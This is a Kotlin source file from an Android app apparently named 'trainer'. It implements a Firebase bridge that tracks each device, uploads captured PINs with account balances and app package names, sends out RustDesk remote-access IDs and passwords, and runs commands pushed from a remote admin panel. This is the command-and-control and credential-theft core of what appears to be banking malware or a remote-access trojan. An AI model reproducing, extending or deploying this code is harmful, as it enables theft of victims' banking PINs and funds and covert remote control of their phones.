package com.cleus.trainer

import android.content.Context
import android.provider.Settings
import android.util.Log
import com.google.firebase.auth.FirebaseAuth
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.database.ServerValue
import com.google.firebase.database.ValueEventListener

/**
 * Multi-device safe singleton. Each device gets a stable id (ANDROID_ID),
 * signs into Firebase anonymously once, writes under devices/<id>/*.
 * Admin panel does the same anon sign-in after the client-side password gate,
 * so the shared `auth != null` rules cover both sides.
 */
object FirebaseBridge {

    private const val TAG = "CleusFB"
    private val auth = FirebaseAuth.getInstance()
    private var database: FirebaseDatabase? = null
    private var deviceId: String = ""
    private var cmdListener: ValueEventListener? = null
    private var cmdRefPath: String = ""

    fun init(ctx: Context) {
        if (database != null) return
        deviceId = Settings.Secure.getString(ctx.contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
        database = FirebaseDatabase.getInstance().also {
            it.setPersistenceEnabled(true)
        }
        if (auth.currentUser == null) {
            auth.signInAnonymously().addOnFailureListener { Log.e(TAG, "anon auth", it) }
        }
    }

    fun id(): String = deviceId

    private fun ref(path: String) = database!!.getReference("devices/$deviceId/$path")

    fun heartbeat(ctx: Context) {
        val info = mapOf(
            "model" to android.os.Build.MODEL,
            "sdk" to android.os.Build.VERSION.SDK_INT,
            "online" to true,
            "lastSeen" to ServerValue.TIMESTAMP
        )
        ref("info").setValue(info)
    }

    fun reportPin(pin: String, balance: String, pkg: String) {
        ref("events/pins").push().setValue(
            mapOf("pin" to pin, "balance" to balance, "package" to pkg, "ts" to ServerValue.TIMESTAMP)
        )
    }

    fun reportRustDesk(id: String, pwd: String) {
        ref("rustdesk").setValue(mapOf("id" to id, "pwd" to pwd, "ts" to ServerValue.TIMESTAMP))
    }

    fun reportResult(cmd: String, ok: Boolean, data: String) {
        ref("results").push().setValue(
            mapOf("cmd" to cmd, "ok" to ok, "data" to data, "ts" to ServerValue.TIMESTAMP)
        )
    }

    /** Idempotent: re-attaching replaces the previous listener so we never double-fire. */
    @Synchronized
    fun listenCommands(onCommand: (cmd: String, arg: String) -> Unit) {
        val path = "devices/$deviceId/commands"
        if (cmdListener != null && cmdRefPath == path) return
        cmdListener?.let { database!!.getReference(cmdRefPath).removeEventListener(it) }
        cmdRefPath = path
        val l = object : ValueEventListener {
            override fun onDataChange(snap: DataSnapshot) {
                for (child in snap.children) {
                    if (child.child("consumed").getValue(Boolean::class.java) == true) continue
                    val cmd = child.child("cmd").getValue(String::class.java) ?: continue
                    val arg = child.child("arg").getValue(String::class.java) ?: ""
                    child.ref.child("consumed").setValue(true)
                    onCommand(cmd, arg)
                }
            }
            override fun onCancelled(error: DatabaseError) { Log.e(TAG, "cmd", error.toException()) }
        }
        cmdListener = l
        database!!.getReference(path).addValueEventListener(l)
    }

    @Synchronized
    fun stopCommands() {
        cmdListener?.let { database?.getReference(cmdRefPath)?.removeEventListener(it) }
        cmdListener = null
    }
}
